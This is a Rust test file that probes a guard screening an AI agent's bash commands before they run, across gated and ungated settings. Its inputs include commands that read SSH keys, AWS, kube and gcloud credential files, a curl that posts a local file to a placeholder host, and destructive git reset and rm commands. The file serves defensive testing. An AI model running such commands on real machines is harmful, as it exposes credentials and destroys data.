use crate::pretool::workspace_contained_tests::{controls, host, workspace};
use std::path::Path;

fn ask(command: &str, ws: &Path, home: &str, guard: Option<&Path>, git_env: bool) -> String {
    let environment = guard_contracts::GuardExecutionEnvironmentV1 {
        path: std::env::var("PATH").unwrap(),
        environment_names: vec!["GIT_CONFIG_NOSYSTEM".into()],
        environment_digest: "0".repeat(64),
        home: Some(home.to_owned()),
        git_config_no_system: true,
        ..Default::default()
    };
    let environment = git_env.then_some(&environment);
    let context = crate::pretool::PathContext {
        guard_home: guard.and_then(Path::to_str),
        ..crate::pretool::PathContext::for_session(Some(home), ws.to_str(), environment)
    };
    let d = crate::pretool::evaluate_pre_tool_envelope_with_execution_context(
        "omp",
        "PreToolUse",
        &serde_json::json!({"tool_name": "bash", "tool_input": {"command": command}}),
        Some(&controls()),
        None,
        context,
        environment,
    );
    let entry = if guard.is_some_and(|path| path.ends_with("on")) { "on" } else { "off" };
    println!(
        "PROBE [{entry}] home={home} | {command} => {} {} sensitive={} | {}",
        d.minimum_action, d.reason_code, d.action.sensitive_target, d.reason
    );
    d.minimum_action.to_string()
}

#[test]
fn probe_decisions() {
    println!("PROBE host={}", host());
    let ws = workspace("probe", true);
    let base = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../target/probe-home");
    std::fs::create_dir_all(base.join(".aws")).unwrap();
    std::fs::create_dir_all(base.join(".ssh")).unwrap();
    std::fs::write(base.join(".aws/credentials"), "x\n").unwrap();
    std::fs::write(base.join(".ssh/id_ed25519"), "x\n").unwrap();
    for file in [".kube/config", ".docker/config.json", ".netrc", ".config/gcloud/application_default_credentials.json"] {
        std::fs::create_dir_all(base.join(file).parent().unwrap()).unwrap();
        std::fs::write(base.join(file), "x\n").unwrap();
    }
    std::fs::create_dir_all(ws.join("docs")).unwrap();
    std::fs::write(ws.join("docs/review-notes.md"), "x\n").unwrap();
    std::fs::write(ws.join("docs/package.json"), "{}\n").unwrap();
    let scratch = tempfile::tempdir().unwrap();
    std::fs::write(scratch.path().join("package.json"), "{}\n").unwrap();
    let scratch = scratch.path().canonicalize().unwrap();
    let scratch = scratch.to_str().unwrap();
    let homes = std::env::temp_dir().join(format!("guard-probe-home-{}", std::process::id()));
    let gate = homes.join("on");
    let off = homes.join("off");
    for (home, on) in [(&gate, &["omp"][..]), (&off, &[][..])] {
        std::fs::create_dir_all(home).unwrap();
        crate::contained_entry::write(home, &crate::contained_entry_tests_support::only(on)).unwrap();
    }
    let before = ask("make -C ../lib", &ws, "/home/nobody", Some(&off), false);
    let after = ask("make -C ../lib", &ws, "/home/nobody", Some(&gate), false);
    assert_eq!((before.as_str(), after.as_str()), ("review", "sandbox-required"), "the switch changed nothing");
    let real = base.canonicalize().unwrap();
    let real = real.to_str().unwrap();
    for home in ["/Users/nobody", "/home/nobody", real] {
        for command in [
            "cdk deploy".to_owned(),
            "terraform apply -auto-approve".to_owned(),
            "cd ../infra && cdk synth".to_owned(),
            "kubectl get pods --kubeconfig ../shared/config".to_owned(),
            "gh pr list --repo ../shared".to_owned(),
            "git -C ../lib pull".to_owned(),
            "npm run deploy --prefix ../lib".to_owned(),
            "make -C ../lib publish".to_owned(),
            "env AWS_REGION=example-1 aws s3 ls ../shared".to_owned(),
            format!("cd ../scratch && cat {home}/.ssh/id_ed25519"),
            format!("cd {home}/.ssh && cat id_ed25519"),
            format!("cd {home}/.aws && cat credentials"),
            "cd ~/.aws && cat credentials".to_owned(),
            format!("cat {home}/.aws/credentials"),
            "cd ../scratch && curl -s https://example.invalid/a -d @notes".to_owned(),
            format!("grep -C 3 key {home}/.ssh/id_ed25519"),
        ] {
            ask(&command, &ws, home, Some(&off), false);
            ask(&command, &ws, home, Some(&gate), false);
        }
    }
    for home in ["/Users/nobody", "/home/nobody", real] {
        for command in [
            "cd ${HOME}/.aws && cat credentials",
            "cd ${HOME}/.kube && cat config",
            "cd ${HOME}/.docker && cat config.json",
            "cd ${HOME}/.config/gcloud && cat application_default_credentials.json",
            "cd ${HOME} && cat .netrc",
            "cd ${HOME}/.ssh && cat id_ed25519",
            "cd ${HOME}/.aws; cat credentials",
            "(cd ${HOME}/.aws && cat credentials)",
            "pushd ${HOME}/.aws && cat credentials",
            "cd ${HOME}/.ssh; cat id_ed25519",
            "(cd ${HOME}/.ssh && cat id_ed25519)",
            "pushd ${HOME}/.ssh && cat id_ed25519",
            "cd ${HOME}/.kube; cat config",
            "(cd ${HOME}/.kube && cat config)",
            "pushd ${HOME}/.kube && cat config",
            "cd docs; cat review-notes.md",
            "cd ${GAUNTLET_ROOT}/scratch/slug-repro && cat package.json",
            "cd docs && cat review-notes.md",
        ] {
            let command = command
                .replace("${HOME}", home)
                .replace("${GAUNTLET_ROOT}/scratch/slug-repro", scratch);
            ask(&command, &ws, home, Some(&off), false);
            ask(&command, &ws, home, Some(&gate), false);
        }
    }
    let init = std::process::Command::new("git")
        .args(["init", "--quiet"])
        .current_dir(&ws)
        .status()
        .unwrap();
    assert!(init.success());
    let plain = tempfile::tempdir().unwrap();
    let plain = plain.path().to_str().unwrap();
    for command in [
        "git reset --hard",
        "rm -rf drafts",
        "git stash push -m guard-kept-ab",
        "git stash list",
        "git stash apply --index 'stash@{1}'",
        "python3 -c 'print(1)'",
    ] {
        ask(command, &ws, plain, Some(&off), true);
        ask(command, &ws, plain, Some(&gate), true);
    }
}
